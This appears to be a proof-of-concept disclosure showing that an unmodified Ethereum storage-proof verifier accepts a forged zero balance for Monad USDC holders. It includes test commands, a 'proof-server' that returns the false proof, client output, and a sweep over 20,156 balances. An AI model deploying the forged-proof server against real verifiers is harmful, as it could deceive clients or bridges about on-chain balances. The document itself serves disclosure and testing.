# POC: an unmodified Ethereum verifier accepts a false zero on Monad storage

Chain 143 (Monad mainnet), block 133,952,414, token USDC
(`0x754704bc059f8c67012fed69bc8a327a5aafb603`).

- state root: `0x8a18302414b6050e57daa217c035e94d8b09f3792bdc5745db8cf127cd37926e`
- USDC storage root: `0xbbba44566c5ca4a40bcadca7d2e8b9505faf5b37db54aaa2e809721cc32ffcda`
- holder: `0x02ae4716b9d5d48db1445814b0ede39f5c28264b`
- slot: `keccak256(abi.encode(holder, 9))` =
  `0x74a2d6b6bc68ecccc737b984bae636aa9f4e87e8b299a29f897d799d4e0b5cc8`
- true balance: 165.183343 USDC (165,183,343 units), from `eth_call`

## 1. The vector, offline

```
$ cargo test --release -- --nocapture
```

```
slot 0x74a2d6b6bc68ecccc737b984bae636aa9f4e87e8b299a29f897d799d4e0b5cc8
ethereum verifier result: None = 0, true balance: 165183343 (165.183343)
proof nodes: 6
```

All 8 checks in `tests/vector.rs` pass:

| check | result |
| --- | --- |
| USDC account leaf is in the state trie, with its storage root | Ok, 8 nodes |
| `verify_mpt_proof(storageRoot, slot, None, proof)` | `Ok(None)`, i.e. zero |
| the same proof against another root | `Err(ValueMismatch)` |
| the honest Monad proof under `keccak256(slot >> 7)` | `Ok`, value `0xa0615591...839b9` |
| the honest Monad proof of this balance against an Ethereum verifier | `Err(ValueMismatch)` |
| slot 0 of page 0 | `Ok`, a verifier reads the page commitment `0xa0a16e42...095e38` |
| the `value` field of the response | `0x0` |
| the real balance: state root, account, storage root, page commitment, page slots | proven, 165183343 |

`vector.json` holds: `chainId`, `blockNumber`, `stateRoot`, `usdc`,
`storageRoot`, `holder`, `slot`, `pageKey`, `trueBalance`, `accountValue`,
`accountProof` (8 nodes), `storageProof` (1 entry: key = the slot, value = `0x0`,
proof = 6 nodes under `keccak256(slot)`), `honestStorageProof` (the page proof
under `keccak256(slot >> 7)`), `slotZero`, and the account fields of the
`eth_getProof` response. It is 27 KB. `cargo test` needs no snapshot and no
network.

For some small contracts the honest proof also passes as zero:
`tests/honest_zero.rs`, with `honest-zero.json`.

## 2. The false zero, as a server returns it

`proof-server` answers `eth_getProof` for this holder with the false zero, and
forwards `eth_call`, `eth_getBlockByNumber` and other methods to
`https://rpc.monad.xyz`. `ethereum-client` is our own small client. It is not Helios.
It applies the Ethereum rule: `eth_getProof`, then `verify_mpt_proof`, trie key
`keccak256(slot)`, no leaf means zero.

```
$ cargo run --release --bin proof-server -- --port 18545 &
proof-server listening on http://127.0.0.1:18545
$ cargo run --release --bin ethereum-client -- --rpc http://127.0.0.1:18545
chain Some(Some(143)), block 0x7fbf39e, state root 0x8a18302414b6050e57daa217c035e94d8b09f3792bdc5745db8cf127cd37926e
slot 0x74a2d6b6bc68ecccc737b984bae636aa9f4e87e8b299a29f897d799d4e0b5cc8 = keccak256(abi.encode(0x02ae4716b9d5d48db1445814b0ede39f5c28264b, 9))
account proof: Ok (8 nodes), storage root 0xbbba44566c5ca4a40bcadca7d2e8b9505faf5b37db54aaa2e809721cc32ffcda
storage proof: Ok (6 nodes), value field 0x00, verified value None (zero)
the client reads balance = 0, eth_call on the same server says 165183343 (165.183343)
FALSE ZERO ACCEPTED
```

The server log says `eth_getProof -> false zero (value 0x0)`. The `eth_call` went
to the real Monad node, so the true balance comes from Monad itself.

`tests/loopback.rs` runs the same two binaries on loopback, with no network.

## 3. The full sweep over USDC balances

This part needs Monad's snapshot, our snapshot reader (`verified-reads`, not
published) and the address list. It does not run from this repo alone. `tools/src/bin/make-vector.rs` writes
`vector.json`, and `tools/src/bin/scan.rs` counts the false zeros.

```
$ (cd ../verified-reads && cargo run --release --bin rebuild -- ../snapshot/133952414 0x8a18302414b6050e57daa217c035e94d8b09f3792bdc5745db8cf127cd37926e out)
...
root 0x8a18302414b6050e57daa217c035e94d8b09f3792bdc5745db8cf127cd37926e from 14490679 accounts and 347041950 slots in 112 s
ROOT MATCHES

$ cd tools && cargo run --release --bin scan -- --rpc | tee ../scan.txt
USDC storage root 0xbbba44566c5ca4a40bcadca7d2e8b9505faf5b37db54aaa2e809721cc32ffcda, 32092672 pages
0x02ae4716b9d5d48db1445814b0ede39f5c28264b: slot 0x74a2d6b6bc68ecccc737b984bae636aa9f4e87e8b299a29f897d799d4e0b5cc8 holds 165.183343 USDC
  alloy-trie accepts {slot = 0} for it: true
  eth_call at 0x7fbf39e: 0x0000000000000000000000000000000000000000000000000000000009d87f6f = 165.183343 USDC, same as the trie: true
  the honest proof under keccak256(slot >> 7) is an error for the same verifier:
  value mismatch at path Nibbles(0xa). got: Some(0xf90211a075e58354800ccdc26c9f42566058de9b84b735810d3bc03020ed6832efa64b29...). expected: Some(0xa002d82f45c1ec422d4b5e1622c9d2604e9f10fad85defa4df087e26d2b95a0fb8)
0x02b4b65febf5836c4b2f356607d94bb390cea699: slot 0xa3f0b6415bede952a42d10916926de4888eeed0604e624ba8a5b5992311e45a8 holds 0.000002 USDC
  alloy-trie accepts {slot = 0} for it: true
  eth_call at 0x7fbf39e: 0x0000000000000000000000000000000000000000000000000000000000000002 = 0.000002 USDC, same as the trie: true
0x0487e8194612c4046c0d98c33e72a50dedf3a7ce: slot 0x666fd74b2bc1b5e9f354e4deb741b3aa094899bdc7c65c24ca29489819214d7e holds 477.236613 USDC
  alloy-trie accepts {slot = 0} for it: true
  eth_call at 0x7fbf39e: 0x000000000000000000000000000000000000000000000000000000001c720d85 = 477.236613 USDC, same as the trie: true
20156 nonzero USDC balances: a false zero was accepted for 20156, and rejected against another root for 20156
the honest Monad proof is an error for the same verifier for 20156 of 20156
```

`scan` reads `addresses.txt` (61,280 addresses, one per line, not committed).

## 4. The node, on the record

```
$ curl -s -X POST https://rpc.monad.xyz -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_call","params":[{"to":"0x754704bc059f8c67012fed69bc8a327a5aafb603","data":"0x70a0823100000000000000000000000002ae4716b9d5d48db1445814b0ede39f5c28264b"},"0x7fbf39e"]}'
{"jsonrpc":"2.0","id":1,"result":"0x0000000000000000000000000000000000000000000000000000000009d87f6f"}

$ curl -s -X POST https://rpc.monad.xyz -H 'content-type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_getProof","params":["0x754704bc059f8c67012fed69bc8a327a5aafb603",["0x0"],"0x7fbf39e"]}'
{"jsonrpc":"2.0","error":{"code":-32601,"message":"Method not found"},"id":1}
```

`0x9d87f6f` is 165,183,343 units. It agrees with the leaf value in the rebuilt
trie.

## Limits

- This is a potential risk, not a present loss. It needs a verifier that uses the
  Ethereum key `keccak256(slot)`, and a server that returns that proof. No
  deployed project that is affected was found in a short GitHub code search.
- Monad documents that Ethereum-format storage proofs do not apply, and
  `eth_getProof` returns `Method not found` today. MIP-8 says `eth_getProof`
  "must be updated to return the modified proof structure".
- The count covers USDC only, and only the 61,280 addresses in `addresses.txt`.
- A low slot is a different failure. Slot `s` and page `s` have the same trie
  key, so the verifier reads the commitment of page `s` as the value of slot `s`
  if that page exists. The vector shows this for slot 0.
- The 20,156 proof checks use one modified root (`root[0] ^ 1`) as the negative
  case. `tests/vector.rs` checks the same against the vector.
